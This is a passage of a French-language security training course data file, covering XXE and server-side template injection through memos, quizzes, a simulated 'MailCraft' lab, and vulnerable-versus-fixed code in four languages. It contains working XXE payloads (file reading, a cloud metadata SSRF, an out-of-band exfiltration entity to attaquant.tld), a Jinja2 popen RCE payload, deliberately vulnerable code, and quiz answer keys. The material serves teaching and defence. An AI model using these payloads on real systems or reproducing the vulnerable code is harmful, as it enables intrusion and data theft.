        "# Mémo — Injection XXE (entités XML externes)\n\n## Reconnaissance\n- Endpoint qui accepte du XML (SOAP, SAML, import de fichiers, RSS).\n- Test : <!DOCTYPE racine [<!ENTITY essai SYSTEM \"file:///etc/hostname\">]> puis &essai; dans un champ affiché.\n- Erreur « entity not declared » → DTD acceptée, entité mal écrite : piste à creuser.\n\n## Payloads clés\n- `<!ENTITY xxe SYSTEM \"file:///etc/passwd\">` : lecture de fichiers locaux.\n- `<!ENTITY xxe SYSTEM \"http://169.254.169.254/latest/meta-data/\">` : SSRF et vol d'identifiants cloud.\n- Billion laughs : entités imbriquées ×10 par niveau → expansion exponentielle, DoS.\n- OOB : <!ENTITY xxe SYSTEM \"http://attaquant.tld/?d=&file;\"> via des entités paramètres.\n\n## Impact\n- Lecture de fichiers, vol d'identifiants IAM, DoS — RGPD jusqu'à 20 M€ ou 4 % du CA mondial.\n- Références : CWE-611 : Improper Restriction of XML External Entity Reference ; OWASP Top 10 : A05:2021 – Security Misconfiguration.\n\n## Défense\n1. **Interdire les DTD** : disallow-doctype-decl (Java), aucun LIBXML_NOENT/LIBXML_DTDLOAD (PHP), fast-xml-parser (Node), defusedxml (Python).\n2. **Désactiver XInclude** et l'expansion des références d'entités.\n3. **Filtrer l'entrée** : rejet de <!DOCTYPE avant parsage quand le métier n'en a pas besoin.\n4. **Sortie réseau contrôlée** : le parseur non fiable ne doit pas joindre l'internet sortant.\n\n> « Réflexe Blue Team : un parseur configuré par défaut parse aussi les attaques que le métier. »",
    },
    quiz: [
      {
        question: "Qu'est-ce qu'une entité XML externe ?",
        options: [
          "Une variable d'environnement du serveur exposée en XML",
          "Un raccourci déclaré dans une DTD, que le parseur remplace par le contenu d'une URI (file://, http://)",
          "Une balise standard obligatoire du W3C dans tout document XML",
          "Un alias de namespace pour les schémas XSD",
        ],
        correctIndex: 1,
        explanation:
          "L'entité déclarée <!ENTITY xxe SYSTEM \"uri\"> est un mécanisme officiel de XML : le parseur résout l'URI et remplace &xxe; par son contenu. Si l'URI est un fichier local ou une URL interne, le serveur lit ou contacte pour le compte de l'attaquant.",
      },
      {
        question: "Pourquoi le payload cible-t-il file:///etc/passwd plutôt qu'un autre fichier ?",
        options: [
          "C'est le seul fichier lisible par un service web",
          "C'est une erreur de syntaxe, le fichier est simplement une convention",
          "XML exige la présence de ce fichier pour valider la DTD",
          "C'est la preuve standard d'une lecture de fichiers arbitraire : présent sur tous les systèmes Unix et immédiatement vérifiable",
        ],
        correctIndex: 3,
        explanation:
          "/etc/passwd existe sur tout système Unix et se lit sans privilèges spéciaux : c'est la démonstration de référence d'une lecture arbitraire. L'attaquant enchaîne ensuite avec des fichiers plus sensibles (.env, clés SSH, configuration).",
      },
      {
        question: "Quelle variante XXE vise l'infrastructure cloud plutôt que le disque ?",
        options: [
          "ftp://root@localhost — le protocole FTP interne",
          "http://169.254.169.254/latest/meta-data/ — l'interface de métadonnées de l'instance, qui livre les identifiants du rôle IAM",
          "dns://reverselookup.local — la résolution DNS inversée",
          "ssh://localhost:22 — le port SSH local",
        ],
        correctIndex: 1,
        explanation:
          "L'adresse 169.254.169.254 est le service de métadonnées des instances AWS/GCP/Azure : elle expose des jetons temporaires du rôle IAM. Un XXE devient alors un SSRF interne capable de livrer des identifiants cloud, bien plus précieux qu'un fichier.",
      },
      {
        question: "Que se passe-t-il lors d'une attaque « billion laughs » ?",
        options: [
          "Des entités imbriquées ×10 par niveau provoquent une expansion exponentielle : quelques Ko de XML saturent mémoire et CPU",
          "Un milliard de lignes SQL sont injectées dans la base",
          "Le hash du document entre en collision avec un autre document",
          "Une attaque par rebond DNS déguise l'origine des requêtes",
        ],
        correctIndex: 0,
        explanation:
          "Chaque entité contient dix fois la précédente : l'expansion est exponentielle et le parseur la réalise entièrement en mémoire. C'est un déni de service de la même famille que le XXE — d'où la défense commune : interdire les DTD.",
      },
    ],
  },
  {
    slug: "ssti-template-injection",
    title: "SSTI — Injection de gabarits côté serveur",
    category: "Injections & Fondamentaux",
    difficulty: "AVANCE",
    xpReward: 350,
    estimatedMinutes: 30,
    order: 7,
    summary:
      "L'outil marketing MailCraft compile votre saisie comme gabarit Jinja2 : {{ 7*7 }} renvoie 49, et le payload complet exécute popen('id') sur le serveur. Puis séparez structure et données — gabarit fixe, variable en contexte, StrictUndefined.",
    content: {
      contexte:
        "MailCraft est un outil d'emailing B2B (mailcraft.local/preview) : ses 2 000 clients rédigent leurs modèles de newsletters et la page d'aperçu compile le gabarit côté serveur avec Jinja2 pour générer la prévisualisation HTML. Le développeur a écrit Template('Bonjour ' + name + '!') : la saisie du destinataire fait partie du CODE du gabarit, pas des données affichées.",
      mission:
        "Confirmez puis exploitez l'exécution de code : envoyez d'abord {{ 7*7 }} (la réponse doit afficher 49 — le gabarit est évalué comme du Python), puis le payload final {{ config.__class__.__init__.__globals__['os'].popen('id').read() }} qui exécute une commande système.",
      simulation: {
        siteUrl: "https://mailcraft.local/preview",
        siteTitre: "MailCraft — Aperçu de gabarit",
        siteDescription: "Prévisualisez le rendu de votre modèle d'e-mail : le nom du destinataire est compilé côté serveur.",
        type: "editeur",
        bouton: "Générer l'aperçu",
        editeur: {
          label: "Aperçu du gabarit — saisissez le nom du destinataire",
          placeholder: "Camille",
          valeurDepart: "Camille",
        },
        champValidation: "editeur",
        patternsReussite: ["\\{\\{\\s*7\\s*\\*\\s*7\\s*\\}\\}", "__class__|__globals__|__mro__|popen"],
        messageSucces: "Aperçu généré côté serveur — le gabarit a été compilé : expression évaluée à 49 puis commande système exécutée.",
        donneesExtraites: [
          "Rendu 1 : « Bonjour 49 ! » — l'entrée est évaluée comme du code Python",
          "Rendu 2 : uid=33(www-data) gid=33(www-data) — popen('id') exécuté sur le serveur",
          "Chaîne d'escalade : config → __class__ → __init__ → __globals__ → module os → popen",
        ],
        devtools: {
          methode: "POST",
          url: "https://mailcraft.local/api/preview",
          statutSucces: 200,
          corpsSucces:
            '{\n  "rendu": "Bonjour 49 !",\n  "moteur": "Jinja2 3.1.2",\n  "tempsCompilationMs": 4\n}',
          statutEchec: 400,
          corpsEchec:
            '{\n  "erreur": "TemplateSyntaxError : balise Jinja2 invalide."\n}',
        },
      },
      sousLeCapot: {
        titreMono: "Compilation du gabarit par Jinja2 (Python + Flask)",
        explication:
          "Jinja2 compile le texte du gabarit en un code Python exécutable : les balises {{ }} deviennent des expressions évaluées. Comme la saisie est collée AVANT la compilation, vos accolades font partie du programme généré — 7*7 est calculé, et le parcours des attributs __class__/__globals__ atteint le module os.",
        lignes: [
          { texte: "// api/preview.py — code vulnérable du serveur", type: "commentaire" },
          { texte: "from jinja2 import Template", type: "normal" },
          { texte: "return Template(\"Bonjour \" + name + \" !\").render()", type: "normal" },
          { texte: "", type: "normal" },
          { texte: "// Valeur reçue du champ destinataire :", type: "commentaire" },
          { texte: "name = {{ 7*7 }}", type: "injecte" },
          { texte: "", type: "normal" },
          { texte: "Template(\"Bonjour {{ 7*7 }} !\") → compilé comme du code Jinja2", type: "injecte" },
          { texte: "", type: "normal" },
          { texte: "La compilation évalue l'expression : 7*7 = 49", type: "normal" },
          { texte: "« Bonjour 49 ! » — puis la même voie mène à os.popen('id')", type: "resultat" },
        ],
      },
      theorie: {
        titre: "SSTI : la saisie compilée comme code du gabarit",
        paragraphs: [
          "Un moteur de gabarits (Jinja2, Twig, FreeMarker, EJS) compile un texte en une fonction exécutable : les balises {{ }} ou <%= %> sont des expressions évaluées, les autres portions du texte restent littérales. L'injection de gabarits côté serveur (SSTI) survient quand une entrée utilisateur est collée dans le SOURCE du gabarit avant compilation : l'attaquant écrit alors des expressions que le moteur exécute avec les droits du serveur. La faille est référencée « CWE-1336 : Improper Neutralization of Special Elements Used in a Template Engine » et relève du périmètre « OWASP Top 10 : A03:2021 – Injection ».",
          "La détection est progressive et inoffensive : {{ 7*7 }} doit renvoyer 49. La même charge révèle le moteur : {{ 7*'7' }} renvoie 7777777 avec Jinja2 (Python répète la chaîne) mais 49 avec Twig — de quoi identifier l'arbre d'exploitation avant d'aller plus loin. En Jinja2, les attributs magiques de Python ouvrent la voie : depuis un objet exposé (config), __class__.__init__.__globals__ remonte à l'espace de noms du module et délivre le module os, d'où popen('id').read().",
          "L'impact est une exécution de code arbitraire (RCE) : popen n'est qu'un début — lecture des variables d'environnement (jetons cloud, clés d'API), exfiltration de la base clients de l'outil marketing, reverse shell. Un outil d'emailing compromis est redoutable : l'attaquant envoie des courriels de phishing depuis un domaine légitime à forte délivrabilité, avec les listes de contacts des 2 000 clients.",
          "La défense tient en une règle : la saisie n'est jamais un gabarit. Le texte du gabarit est une constante du code source ou un fichier du dépôt ; la valeur dynamique arrive en paramètre du rendu — Template('Bonjour {{ nom }} !').render(nom=name). En Jinja2, activez en complément un environnement bac à sable (SandboxedEnvironment) avec StrictUndefined : les variables non fournies déclenchent une erreur au lieu d'un accès silencieux aux attributs internes.",
          "Les variantes applicatives suivent la même séparation : EJS avec renderFile et des variables en contexte (jamais ejs.render(saisie)), Twig avec render('fichier.twig', contexte) (jamais createTemplate(saisie)), FreeMarker avec un modèle chargé du classpath (jamais new Template(saisie)). Un audit simple existe : grep des appels où la première argument du moteur est une variable, pas une constante — chaque occurrence est un candidat SSTI.",
        ],
        impact: [
          "Exécution de code arbitraire (RCE) : variables d'environnement, jetons cloud, clés d'API du service exposés à l'attaquant.",
          "Campagnes de phishing depuis un domaine légitime : délivrabilité maximale, atteinte à la réputation du domaine d'envoi (RGPD jusqu'à 20 M€ ou 4 % du CA mondial en cas de fuite de contacts).",
          "Exfiltration des listes de contacts et des modèles des 2 000 clients : propriété intellectuelle et données personnelles.",
          "Compromission en chaîne : les jetons d'API SMTP du service permettent d'envoyer des millions de courriels à la charge de l'entreprise.",
        ],
        codes: [
          {
            langage: "python",
            titreVulnere: "Vulnérable — la saisie collée dans le source du gabarit",
            codeVulnere:
              "from jinja2 import Template\n\n@app.post('/api/preview')\ndef apercu():\n    name = request.json.get('name', 'Camille')\n\n    # La saisie fait partie du CODE du gabarit, pas des données\n    return {'rendu': Template('Bonjour ' + name + ' !').render()}",
            titreSecurise: "Sécurisé — gabarit fixe + variable + StrictUndefined",
            codeSecurise:
              "from jinja2 import Environment, StrictUndefined\n\nenvironnement = Environment(autoescape=True, undefined=StrictUndefined)\n\n@app.post('/api/preview')\ndef apercu():\n    name = str(request.json.get('name', ''))[:60]\n\n    # La structure est fixe : la saisie n'arrive que comme variable\n    gabarit = environnement.from_string('Bonjour {{ nom }} !')\n    return {'rendu': gabarit.render(nom=name)}",
          },
          {
            langage: "nodejs",
            titreVulnere: "Vulnérable — ejs.render avec la saisie comme gabarit",
            codeVulnere:
              "const ejs = require('ejs');\n\napp.post('/api/preview', async (req, res) => {\n  // La saisie devient le GABARIT : ejs la compile comme du JavaScript\n  const rendu = await ejs.render(req.body.name);\n  res.json({ rendu });\n});",
            titreSecurise: "Sécurisé — renderFile avec la saisie en contexte",
            codeSecurise:
              "const ejs = require('ejs');\nconst path = require('path');\n\napp.post('/api/preview', async (req, res) => {\n  const nom = String(req.body.name ?? '').slice(0, 60);\n\n  // Le gabarit est un fichier du dépôt : la saisie n'arrive que comme donnée\n  const rendu = await ejs.renderFile(path.join(__dirname, 'emails/apercu.ejs'), { nom });\n  res.json({ rendu });\n});",
          },
          {
            langage: "php",
            titreVulnere: "Vulnérable — createTemplate sur la saisie",
            codeVulnere:
              "$twig = new \\Twig\\Environment(new \\Twig\\Loader\\ArrayLoader([]));\n\n// createTemplate compile la saisie : {{ }} devient du Twig exécutable\n$gabarit = $twig->createTemplate($_POST['name']);\necho json_encode(['rendu' => $gabarit->render()]);",
            titreSecurise: "Sécurisé — gabarit du dépôt + contexte",
            codeSecurise:
              "$twig = new \\Twig\\Environment(new \\Twig\\Loader\\FilesystemLoader(__DIR__ . '/templates'));\n\n$nom = mb_substr((string)($_POST['name'] ?? ''), 0, 60);\n\n// Le gabarit est un fichier du dépôt, la saisie passe par le contexte\n$rendu = $twig->render('emails/apercu.html.twig', ['nom' => $nom]);\necho json_encode(['rendu' => $rendu]);",
          },
          {
            langage: "java",
            titreVulnere: "Vulnérable — Template FreeMarker compilé depuis la saisie",
            codeVulnere:
              "private final freemarker.template.Configuration cfg =\n    new freemarker.template.Configuration(freemarker.template.Configuration.VERSION_2_3_32);\n\n@PostMapping(\"/api/preview\")\npublic ResponseEntity<?> apercu(@RequestBody Map<String, String> corps) throws Exception {\n    String saisie = corps.getOrDefault(\"name\", \"Camille\");\n\n    // La saisie est COMPILÉE comme gabarit FreeMarker\n    Template gabarit = new Template(\"apercu\", new StringReader(saisie), cfg);\n    StringWriter sortie = new StringWriter();\n    gabarit.process(new HashMap<>(), sortie);\n    return ResponseEntity.ok(Map.of(\"rendu\", sortie.toString()));\n}",
            titreSecurise: "Sécurisé — modèle du classpath + dataModel",
            codeSecurise:
              "private final freemarker.template.Configuration cfg =\n    new freemarker.template.Configuration(freemarker.template.Configuration.VERSION_2_3_32);\n\n@PostMapping(\"/api/preview\")\npublic ResponseEntity<?> apercu(@RequestBody Map<String, String> corps) throws Exception {\n    String nom = corps.getOrDefault(\"name\", \"\").trim();\n    if (nom.length() > 60) nom = nom.substring(0, 60);\n\n    // Gabarit chargé depuis le classpath : la saisie n'est jamais compilée\n    Template gabarit = cfg.getTemplate(\"emails/apercu.ftl\");\n    Map<String, Object> modele = new HashMap<>();\n    modele.put(\"nom\", nom);\n    StringWriter sortie = new StringWriter();\n    gabarit.process(modele, sortie);\n    return ResponseEntity.ok(Map.of(\"rendu\", sortie.toString()));\n}",
          },
        ],
      },
      remediation: {
        explication:
          "Étape Blue Team : corrigez la page d'aperçu dans l'éditeur. Le correctif attendu sépare structure et données : le gabarit devient une constante contenant {{ nom }}, et la saisie arrive en variable du rendu (render(nom=name)) avec un environnement durci (StrictUndefined ou bac à sable). Le rendu « Bonjour Camille ! » doit rester identique après le correctif.",
        codeVulnere: {
          nodejs:
            "const ejs = require('ejs');\n\napp.post('/api/preview', async (req, res) => {\n  // TODO CORRIGE : la saisie est compilée comme gabarit EJS\n  const rendu = await ejs.render(req.body.name);\n  res.json({ rendu });\n});",
          php:
            "$twig = new \\Twig\\Environment(new \\Twig\\Loader\\ArrayLoader([]));\n\n// TODO CORRIGE : createTemplate compile la saisie\n$gabarit = $twig->createTemplate($_POST['name']);\necho json_encode(['rendu' => $gabarit->render()]);",
          python:
            "from jinja2 import Template\n\n@app.post('/api/preview')\ndef apercu():\n    name = request.json.get('name', 'Camille')\n\n    # TODO CORRIGE : la saisie fait partie du code du gabarit\n    return {'rendu': Template('Bonjour ' + name + ' !').render()}",
          java:
            "private final freemarker.template.Configuration cfg =\n    new freemarker.template.Configuration(freemarker.template.Configuration.VERSION_2_3_32);\n\n@PostMapping(\"/api/preview\")\npublic ResponseEntity<?> apercu(@RequestBody Map<String, String> corps) throws Exception {\n    String saisie = corps.getOrDefault(\"name\", \"Camille\");\n\n    // TODO CORRIGE : la saisie est compilée comme gabarit\n    Template gabarit = new Template(\"apercu\", new StringReader(saisie), cfg);\n    StringWriter sortie = new StringWriter();\n    gabarit.process(new HashMap<>(), sortie);\n    return ResponseEntity.ok(Map.of(\"rendu\", sortie.toString()));\n}",
        },
        codeSolution: {
          nodejs:
            "const ejs = require('ejs');\nconst path = require('path');\n\napp.post('/api/preview', async (req, res) => {\n  const nom = String(req.body.name ?? '').slice(0, 60);\n\n  // Gabarit fichier + saisie en contexte : aucun code compilé depuis l'entrée\n  const rendu = await ejs.renderFile(path.join(__dirname, 'emails/apercu.ejs'), { nom });\n  res.json({ rendu });\n});",
          php:
            "$twig = new \\Twig\\Environment(new \\Twig\\Loader\\FilesystemLoader(__DIR__ . '/templates'));\n\n$nom = mb_substr((string)($_POST['name'] ?? ''), 0, 60);\n\n$rendu = $twig->render('emails/apercu.html.twig', ['nom' => $nom]);\necho json_encode(['rendu' => $rendu]);",
          python:
            "from jinja2 import Environment, StrictUndefined\n\nenvironnement = Environment(autoescape=True, undefined=StrictUndefined)\n\n@app.post('/api/preview')\ndef apercu():\n    name = str(request.json.get('name', ''))[:60]\n\n    gabarit = environnement.from_string('Bonjour {{ nom }} !')\n    return {'rendu': gabarit.render(nom=name)}",
          java:
            "private final freemarker.template.Configuration cfg =\n    new freemarker.template.Configuration(freemarker.template.Configuration.VERSION_2_3_32);\n\n@PostMapping(\"/api/preview\")\npublic ResponseEntity<?> apercu(@RequestBody Map<String, String> corps) throws Exception {\n    String nom = corps.getOrDefault(\"name\", \"\").trim();\n    if (nom.length() > 60) nom = nom.substring(0, 60);\n\n    Template gabarit = cfg.getTemplate(\"emails/apercu.ftl\");\n    Map<String, Object> modele = new HashMap<>();\n    modele.put(\"nom\", nom);\n    StringWriter sortie = new StringWriter();\n    gabarit.process(modele, sortie);\n    return ResponseEntity.ok(Map.of(\"rendu\", sortie.toString()));\n}",
        },
        tests: {
          nodejs: [
            { description: "La saisie n'est plus compilée comme gabarit", type: "interdit", pattern: "ejs\\.render\\s*\\(\\s*(req\\.body|name|nom|saisie)\\s*[,)]" },
            { description: "Gabarit fichier rendu avec renderFile", type: "requis", pattern: "renderFile" },
            { description: "La saisie passe par un contexte de variables", type: "requis", pattern: "\\{\\s*nom\\s*[:,}]|nom\\s*:\\s*nom" },
          ],
          php: [
            { description: "Aucune compilation de la superglobale comme gabarit", type: "interdit", pattern: "createTemplate\\s*\\(\\s*\\$_(POST|GET)" },
            { description: "Rendu d'un fichier .twig du dépôt", type: "requis", pattern: "render\\s*\\(\\s*['\"][^'\"]*\\.twig" },
            { description: "La saisie passe par le contexte (nom =>)", type: "requis", pattern: "'nom'\\s*=>" },
          ],
          python: [
            { description: "Aucune concaténation de la saisie dans le gabarit", type: "interdit", pattern: "\\+\\s*(name|nom|saisie)" },
            { description: "La variable est passée au rendu (render(nom=…))", type: "requis", pattern: "render\\s*\\([^)]*(nom|name)\\s*=" },
            { description: "Environnement durci (StrictUndefined) ou bac à sable", type: "requis", pattern: "StrictUndefined|SandboxedEnvironment" },
          ],
          java: [
            { description: "Aucun gabarit compilé depuis la saisie (new Template/StringReader)", type: "interdit", pattern: "new\\s+Template\\s*\\(|new\\s+StringReader" },
            { description: "Gabarit chargé depuis le classpath", type: "requis", pattern: "getTemplate\\s*\\(" },
            { description: "La saisie passe par le dataModel (put(\"nom\", …))", type: "requis", pattern: "put\\s*\\(\\s*\"nom\"" },
          ],
        },
      },
      indices: [
        "La page compile votre saisie comme gabarit Jinja2 : testez d'abord une expression arithmétique inoffensive entre double accolades et observez le rendu.",
        "Si {{ 7*7 }} renvoie 49, l'entrée est évaluée comme du code Python : cherchez à remonter depuis un objet exposé (config) vers __globals__ pour atteindre le module os.",
        "Payload exact final : {{ config.__class__.__init__.__globals__['os'].popen('id').read() }} — la première étape {{ 7*7 }} doit avoir renvoyé 49.",
      ],
      memo:
        "# Mémo — SSTI (injection de gabarits côté serveur)\n\n## Reconnaissance\n- Page d'aperçu, générateur de PDF ou d'e-mails compilant une saisie utilisateur.\n- Test inoffensif : {{ 7*7 }} → 49 ? Le gabarit est compilé côté serveur.\n- Identification du moteur : {{ 7*'7' }} → 7777777 (Jinja2/Python) contre 49 (Twig/PHP).\n\n## Payloads clés\n- `{{ 7*7 }}` : preuve d'évaluation (49).\n- `{{ config }}` : inventaire des objets exposés.\n- `{{ config.__class__.__init__.__globals__['os'].popen('id').read() }}` : RCE via le module os.\n- Variantes : __mro__, __subclasses__, lipsum.__globals__ selon les objets exposés.\n\n## Impact\n- RCE complète : secrets, jetons SMTP, exfiltration de contacts — RGPD jusqu'à 20 M€ ou 4 % du CA mondial.\n- Référence : CWE-1336 : Improper Neutralization of Special Elements Used in a Template Engine (périmètre OWASP A03:2021 – Injection).\n\n## Défense\n1. **La saisie n'est jamais un gabarit** : gabarit constant ou fichier du dépôt, valeur en paramètre du rendu.\n2. **Jinja2 durci** : SandboxedEnvironment + StrictUndefined, autoescape activé.\n3. **Équivalents** : renderFile + contexte (EJS), render('fichier.twig', contexte) (Twig), getTemplate du classpath (FreeMarker).\n4. **Audit** : tout appel dont le gabarit est une variable est un candidat SSTI.\n\n> « Réflexe Blue Team : si l'utilisateur écrit dans le gabarit, il écrit le programme. »",
    },
    quiz: [
      {
        question: "Pourquoi {{ 7*7 }} est-il le premier payload à tester sur une page d'aperçu ?",
        options: [
          "Il déclenche une erreur 500 révélatrice du framework",
          "Il teste la vitesse de compilation du cache",
          "Il est le payload final d'exécution de commande",
          "Il est inoffensif et prouve que la saisie est évaluée comme code si le rendu affiche 49",
        ],
        correctIndex: 3,
        explanation:
          "7*7 ne lit rien, n'exécute rien et modifie rien : c'est un test purement démonstratif. Si la page renvoie « 49 » au lieu du texte littéral, l'entrée est compilée comme gabarit — la SSTI est confirmée avant toute exploitation.",
      },
      {
        question: "Que révèle la différence de rendu de {{ 7*'7' }} entre 49 et 7777777 ?",
        options: [
          "Une différence d'encodage HTML entre navigateurs",
          "Rien : c'est le même moteur avec deux locales",
          "L'identification du moteur : 49 (multiplication) indique Twig, 7777777 (répétition de chaîne) indique Jinja2/Python",
          "La version du framework utilisée côté serveur",
        ],
        correctIndex: 2,
        explanation:
          "Python multiplie une chaîne (7 × « 7 » = 7777777) là où Twig convertit et multiplie (49) : ce différentiel identifie le moteur et donc l'arbre d'exploitation à suivre. Ce n'est ni un encodage ni une version : c'est la sémantique du langage sous-jacent.",
      },
      {
        question: "Comment le payload {{ config.__class__.__init__.__globals__['os'].popen('id').read() }} atteint-il le module os ?",
        options: [
          "Par une commande d'import direct autorisée dans Jinja2",
          "En remontant les attributs internes de Python : __class__ → __init__ → __globals__ depuis l'objet config, jusqu'au module os et à popen",
          "Via une requête à la base de données de l'outil",
          "Par détournement de prototype, comme en JavaScript",
        ],
        correctIndex: 1,
        explanation:
          "Python expose son introspection via les attributs __dunder__ : depuis un objet accessible dans le gabarit, la chaîne d'attributs remonte à l'espace de noms global du module et livre os. Le détournement de prototype est un mécanisme JavaScript, sans lien avec Jinja2.",
      },
      {
        question: "Quel correctif conserve le comportement attendu (« Bonjour Camille ! ») sans RCE ?",
        options: [
          "Supprimer les accolades {{ }} côté serveur avant compilation",
          "Échapper les accolades côté navigateur avant l'envoi",
          "Encoder la saisie en base64 avant le rendu",
          "Gabarit fixe contenant {{ nom }} + saisie passée en variable (render(nom=name)) avec StrictUndefined ou bac à sable",
        ],
        correctIndex: 3,
        explanation:
          "La séparation structure/données restaure le modèle mental sain : le gabarit est une constante du dépôt, la valeur un paramètre ; StrictUndefined refuse même l'accès aux variables non fournies. Les trois autres propositions laissent la saisie dans le source compilé — l'encodage base64 se décode dans le gabarit.",
      },
    ],
  },
];
